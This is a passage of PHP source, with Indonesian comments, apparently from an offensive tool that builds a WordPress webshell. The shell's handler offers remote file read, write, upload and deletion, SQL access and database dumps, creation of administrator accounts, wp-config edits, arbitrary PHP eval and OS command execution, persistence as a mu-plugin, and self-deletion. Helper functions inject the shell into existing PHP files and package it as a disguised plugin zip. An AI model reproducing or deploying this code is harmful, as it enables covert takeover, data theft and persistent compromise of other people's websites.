$('wpcset').onclick=function(){var k=$('wpck').value,v=$('wpcv').value;if(!k)return;fetch(U('wpconfig'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({set:k,val:v})}).then(function(r){return r.json()}).then(function(j){alert(j.ok?'OK '+j.action+' '+j.key+' (backup: '+j.backup+')':'ERR '+j.error);loadWp('config')})};
$('wpcrest').onclick=function(){if(!confirm('Restore wp-config.php dari backup .bbhx-bak ?'))return;fetch(U('wpconfig')+'&restore=1').then(function(r){return r.json()}).then(function(j){alert(j.ok?'restored':'ERR '+j.error);loadWp('config')})};
loadDir('');
})();
</script>
</body></html>
HTML;
        exit;
    }
    if ($act === 'info') bbhx_s_json(['ok' => true, 'info' => bbhx_s_info()]);
    if ($act === 'ls') bbhx_s_json(bbhx_s_ls(bbhx_s_p('d')));
    if ($act === 'find') bbhx_s_json(bbhx_s_find(bbhx_s_p('d'), bbhx_s_p('q')));
    if ($act === 'read' || $act === 'download') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (!@is_file($f)) {
            if ($act === 'download') { if (!headers_sent()) { @http_response_code(404); @header('Content-Type: text/plain'); } echo 'not found: ' . $f; exit; }
            bbhx_s_json(['ok' => false, 'error' => 'bukan file: ' . $f], 404);
        }
        $sz = @filesize($f);
        if ($act === 'download') {
            while (ob_get_level() > 0) { @ob_end_clean(); }
            if (!headers_sent()) {
                @header('Content-Type: application/octet-stream');
                @header('Content-Disposition: attachment; filename="' . str_replace('"', '', basename($f)) . '"');
                @header('Content-Length: ' . $sz);
            }
            @readfile($f);
            exit;
        }
        $max = 4 * 1024 * 1024;
        $data = @file_get_contents($f, false, null, 0, $max + 1);
        if ($data === false) bbhx_s_json(['ok' => false, 'error' => 'gagal baca file'], 500);
        $trunc = strlen($data) > $max;
        if ($trunc) $data = substr($data, 0, $max);
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo bbhx_s_p('b64') === '1' ? base64_encode($data) : $data;
        exit;
    }
    if ($act === 'write') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (isset($_GET['d']) || isset($_POST['d'])) {
            $data = base64_decode(str_replace([' ', "\n", "\r"], '', bbhx_s_p('d')));
            if ($data === false) $data = '';
        } else {
            $data = (string) @file_get_contents('php://input');
        }
        $dir = dirname($f);
        if (!@is_dir($dir)) @mkdir($dir, 0755, true);
        $n = @file_put_contents($f, $data);
        bbhx_s_json($n === false ? ['ok' => false, 'error' => 'gagal tulis: ' . $f] : ['ok' => true, 'path' => $f, 'bytes' => $n]);
    }
    if ($act === 'upload') {
        $dir = bbhx_s_abs(bbhx_s_p('d'));
        if (!@is_dir($dir)) bbhx_s_json(['ok' => false, 'error' => 'folder tujuan tidak ada: ' . $dir], 400);
        $file = null;
        if (!empty($_FILES)) { foreach ($_FILES as $fl) { if (is_array($fl['name'])) continue; $file = $fl; break; } }
        if (!$file || !isset($file['tmp_name']) || (int) $file['error'] !== 0 || !@is_uploaded_file($file['tmp_name'])) {
            bbhx_s_json(['ok' => false, 'error' => 'tidak ada file ter-upload (field multipart: file)'], 400);
        }
        $name = basename((string) $file['name']);
        $ov = bbhx_s_p('name');
        if ($ov !== '') $name = basename($ov);
        if ($name === '' || $name === '.' || $name === '..') $name = 'upload_' . bin2hex(random_bytes(4)) . '.bin';
        $dest = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $name;
        $ok = @move_uploaded_file($file['tmp_name'], $dest);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $dest, 'size' => @filesize($dest)] : ['ok' => false, 'error' => 'gagal pindah file ke ' . $dest], $ok ? 200 : 500);
    }
    if ($act === 'rm' || $act === 'delete') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (bbhx_s_p('r') === '1') $ok = bbhx_s_rrm($f);
        elseif (@is_dir($f)) $ok = @rmdir($f);
        else $ok = @unlink($f);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f] : ['ok' => false, 'error' => 'gagal hapus: ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'mkdir') {
        if (bbhx_s_p('d') === '') bbhx_s_json(['ok' => false, 'error' => 'd kosong'], 400);
        $d = bbhx_s_abs(bbhx_s_p('d'));
        $ok = @is_dir($d) || @mkdir($d, 0755, true);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $d] : ['ok' => false, 'error' => 'gagal mkdir: ' . $d], $ok ? 200 : 500);
    }
    if ($act === 'rename' || $act === 'mv') {
        if (bbhx_s_p('f') === '' || bbhx_s_p('t') === '') bbhx_s_json(['ok' => false, 'error' => 'f/t kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        $t = bbhx_s_abs(bbhx_s_p('t'));
        $ok = @rename($f, $t);
        bbhx_s_json($ok ? ['ok' => true, 'from' => $f, 'to' => $t] : ['ok' => false, 'error' => 'gagal rename: ' . $f . ' -> ' . $t], $ok ? 200 : 500);
    }
    if ($act === 'chmod') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        $m = bbhx_s_p('m', '0644');
        $ok = @chmod($f, intval($m, 8));
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f, 'mode' => $m] : ['ok' => false, 'error' => 'gagal chmod: ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'sql') bbhx_s_json(bbhx_s_sql(bbhx_s_p('q')));
    if ($act === 'dump') {
        $only = array_values(array_filter(array_map('trim', explode(',', bbhx_s_p('t')))));
        $r = bbhx_s_dump($only, bbhx_s_p('file') === '1');
        bbhx_s_json($r, 500);
    }
    if ($act === 'wpadmin') {
        $u = trim(bbhx_s_p('u')); $p = bbhx_s_p('p'); $e = trim(bbhx_s_p('e')); $role = trim(bbhx_s_p('role', 'administrator'));
        if ($u === '' || $p === '') bbhx_s_json(['ok' => false, 'error' => 'u dan p wajib'], 400);
        $r = bbhx_s_wpadmin($u, $p, $e, $role);
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpplugins') {
        $r = bbhx_s_wpplugins();
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 500);
    }
    if ($act === 'wpcli') {
        $r = bbhx_s_wpcli(bbhx_s_p('c'));
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpusers') {
        $r = bbhx_s_wpusers();
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 500);
    }
    if ($act === 'wpuserdel') {
        $r = bbhx_s_wpdeluser(bbhx_s_p('login'), (int) bbhx_s_p('id'), (int) bbhx_s_p('reassign'));
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpplugin') {
        $r = bbhx_s_wpplugin(bbhx_s_p('op'), bbhx_s_p('file'), bbhx_s_p('zip'));
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpthemes') {
        $r = bbhx_s_wpthemes();
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 500);
    }
    if ($act === 'wpposts') {
        $r = bbhx_s_wpposts(bbhx_s_p('type'), bbhx_s_p('status'), (int) bbhx_s_p('n'), bbhx_s_p('q'));
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 500);
    }
    if ($act === 'wppost') {
        $a = [];
        foreach (['title', 'content', 'status', 'type', 'force'] as $k) {
            if (isset($_GET[$k]) || isset($_POST[$k])) $a[$k] = bbhx_s_p($k);
        }
        if (isset($_GET['id']) || isset($_POST['id'])) $a['id'] = (int) bbhx_s_p('id');
        $r = bbhx_s_wppost(bbhx_s_p('op'), $a);
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpconfig') {
        if (bbhx_s_p('restore') === '1') $r = bbhx_s_wpconfig_restore();
        elseif (isset($_GET['set']) || isset($_POST['set'])) $r = bbhx_s_wpconfig_set(bbhx_s_p('set'), bbhx_s_p('val'));
        else $r = bbhx_s_wpconfig_get();
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'php' || $act === 'eval') {
        $c = bbhx_s_p('c');
        $code = base64_decode($c, true);
        if ($code === false) $code = $c;
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        $err = '';
        ob_start();
        try { eval($code); } catch (Throwable $e) { $err = $e->getMessage(); }
        $o = (string) ob_get_clean();
        echo $o;
        if ($err !== '') echo ($o === '' ? '' : "\n") . '[bbhx] eval error: ' . $err;
        exit;
    }
    if ($act === 'persist') {
        $f = bbhx_s_p('f');
        if ($f === '') {
            $base = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
            if ($base === '') $base = dirname(BBHX_SELF);
            $f = $base . '/wp-content/mu-plugins/bbhx-persist.php';
        }
        $f = bbhx_s_abs($f);
        $dir = dirname($f);
        if (!@is_dir($dir)) @mkdir($dir, 0755, true);
        $data = @file_get_contents(BBHX_SELF);
        $ok = ($data !== false) && (@file_put_contents($f, $data) !== false);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f, 'url' => bbhx_s_url($f), 'bytes' => strlen((string) $data)] : ['ok' => false, 'error' => 'gagal persist ke ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'selfdestruct') {
        if (bbhx_s_p('confirm') !== '1') bbhx_s_json(['ok' => false, 'error' => 'tambah &confirm=1 buat hapus file ini'], 400);
        $ok = @unlink(BBHX_SELF);
        bbhx_s_json($ok ? ['ok' => true, 'deleted' => BBHX_SELF] : ['ok' => false, 'error' => 'gagal hapus: ' . BBHX_SELF]);
    }
    if ($act === 'cmd') {
        $c = bbhx_s_p('c');
        if ($c === '') bbhx_s_json(['ok' => false, 'error' => 'c kosong'], 400);
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo bbhx_s_exec($c, bbhx_s_p('cwd'));
        exit;
    }
    if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
    echo bbhx_s_exec($raw, bbhx_s_p('cwd'));
    exit;
}
PHP;
    $key = str_replace(["'", '\\'], '', (string) $key);
    return str_replace(['__BBHX_KEY__', '__BBHX_LDP__'], [$key, shell_ldpreload_b64()], $code);
}

/** URL endpoint aksi shell v2/v3: <shell>?bbhx=<action>&k=v... (param kosong dilewati). */
function shell_url_action($shellUrl, $action, array $params = []) {
    $q = 'bbhx=' . urlencode((string) $action);
    foreach ($params as $k => $v) {
        if ($v === null || $v === '') continue;
        $q .= '&' . urlencode((string) $k) . '=' . urlencode((string) $v);
    }
    return $shellUrl . (has($shellUrl, '?') ? '&' : '?') . $q;
}

function editor_inline_snippet() {
    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1);
    return "\n" . $code;
}

/** sisipkan snippet setelah tag <?php pertama (biar tetap jalan walau ada guard ABSPATH / panggil fungsi WP) */
function inject_snippet($content) {
    $snippet = editor_inline_snippet();
    if (!preg_match('/<\?php\b/i', $content, $m, PREG_OFFSET_CAPTURE)) {
        return $content . "\n<?php" . $snippet . "\n?>\n";
    }
    $pos = $m[0][1] + strlen('<?php');
    $rest = substr($content, $pos);
    if (preg_match('/^\s*declare\s*\([^)]*\)\s*;/i', $rest, $dm)) $pos += strlen($dm[0]);
    return substr($content, 0, $pos) . $snippet . substr($content, $pos);
}

function editor_snippet() {
    return "\n\n" . shell_code();
}

function local_shell_file() {
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_shell.php';
    file_put_contents($f, shell_code());
    return $f;
}

function zip_store_manual($zipPath, array $files) {
    $local = ''; $central = ''; $offset = 0;
    foreach ($files as $f) {
        list($name, $data) = $f;
        $crc = sprintf('%08X', crc32($data));
        $len = strlen($data);
        $local .= "\x50\x4b\x03\x04"
            . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0)
            . $name . $data;
        $central .= "\x50\x4b\x01\x02"
            . pack('v', 20) . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', 0) . pack('V', $offset)
            . $name;
        $offset += 30 + strlen($name) + $len;
    }
    $eocd = "\x50\x4b\x05\x06"
        . pack('v', 0) . pack('v', 0) . pack('v', count($files)) . pack('v', count($files))
        . pack('V', strlen($central)) . pack('V', strlen($local)) . pack('v', 0);
    return file_put_contents($zipPath, $local . $central . $eocd) !== false;
}

function plugin_zip_file() {
    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1); // buang tag open (file plugin sudah punya)
    $main = "<?php\n/**\n * Plugin Name: BBHX Shell\n * Description: bbhx webshell (generated)\n * Version: 2.0\n * Author: bbhx\n */\n" . $code;
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin.zip';
    if (class_exists('ZipArchive')) {
        @unlink($zipPath);
        $tmpDir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin_src';
        @mkdir($tmpDir, 0777, true);
        file_put_contents($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', $main);
        $z = new ZipArchive();
        $z->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $z->addFile($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', 'bbhxshell/bbhxshell.php');
        $z->close();
    } else {
        zip_store_manual($zipPath, [['bbhxshell/bbhxshell.php', $main]]);
    }
    return $zipPath;
}
